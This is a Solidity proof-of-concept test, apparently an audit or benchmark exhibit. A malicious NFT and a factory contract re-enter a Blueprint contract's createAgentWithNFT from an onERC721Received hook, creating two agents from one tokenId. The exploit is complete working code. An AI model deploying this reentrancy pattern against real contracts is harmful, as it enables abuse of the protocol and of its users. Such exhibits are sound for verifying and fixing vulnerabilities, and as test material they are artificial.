// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprint_9112_L11_r4 {
    function createAgentWithNFT(
        bytes32 projectId,
        string calldata base64Proposal,
        address privateWorkerAddress,
        string calldata serverURL,
        uint256 tokenId
    ) external returns (bytes32 requestID);
}

contract MaliciousNFT_9112_L11_r4 {
    address public immutable owner;

    constructor(address _owner) {
        owner = _owner;
    }

    function ownerOf(uint256) external view returns (address) {
        return owner;
    }
}

contract ReentrantFactory_9112_L11_r4 {
    address public immutable blueprint;
    bytes32 public constant PROJECT_ID_1 = keccak256("project1");
    bytes32 public constant PROJECT_ID_2 = keccak256("project2");
    string public constant PROPOSAL = "proposal";
    string public constant SERVER_URL = "https://x";

    uint256 public agentCount;
    bool private inHook;

    constructor(address _blueprint) {
        blueprint = _blueprint;
    }

    function execute() external {
        IBlueprint_9112_L11_r4(blueprint).createAgentWithNFT(
            PROJECT_ID_1, PROPOSAL, address(0), SERVER_URL, 1
        );
        agentCount++;
    }

    function onERC721Received(address, address, uint256, bytes calldata)
        external
        returns (bytes4)
    {
        if (!inHook) {
            inHook = true;
            IBlueprint_9112_L11_r4(blueprint).createAgentWithNFT(
                PROJECT_ID_2, PROPOSAL, address(0), SERVER_URL, 1
            );
            agentCount++;
        }
        return this.onERC721Received.selector;
    }
}

contract Exploit_9112_L11_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        ReentrantFactory_9112_L11_r4 factory = new ReentrantFactory_9112_L11_r4(address(blueprint));
        MaliciousNFT_9112_L11_r4 nft = new MaliciousNFT_9112_L11_r4(address(factory));

        _attacker(address(factory));
        _attacker(address(0xB0B));
        _protocol(address(blueprint));

        blueprint.setNFTContractAddress(address(nft));

        vm.prank(address(0xB0B));
        factory.execute();

        assertEq(
            factory.agentCount(),
            2,
            "reentrancy did not create a second agent from the same tokenId"
        );
    }
}
